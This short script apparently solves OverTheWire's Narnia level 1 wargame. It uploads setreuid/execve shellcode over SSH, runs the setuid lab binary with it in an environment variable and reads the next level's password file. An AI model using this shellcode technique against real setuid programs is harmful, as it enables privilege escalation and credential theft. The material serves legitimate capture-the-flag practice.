// OverTheWire Narnia level 1 -> 2: shellcode in the EGG env var.
// The binary is setuid narnia2, but execve drops the setuid privilege, so the
// shellcode must setreuid(geteuid(), geteuid()) first, then execve("/bin//sh").
let host = "narnia.labs.overthewire.org"
let port = 2226
let s = ssh_connect(host, "narnia1", "PASSWORD", port)

// setreuid(geteuid(), geteuid()); execve("/bin//sh")
let sc = shellcode("x86", "setreuid_execve")

write("sc.bin", sc)
ssh_upload(s, "sc.bin", "/tmp/n1sc")
ssh_exec(s, "printf 'cat /etc/narnia_pass/narnia2\\n' > /tmp/n1cmd")

let out = ssh_exec(s, "EGG=$(cat /tmp/n1sc) /narnia/narnia1 < /tmp/n1cmd")
print(out.stdout)
if out.stderr != "" then
    print("stderr: " + out.stderr)
end

ssh_close(s)
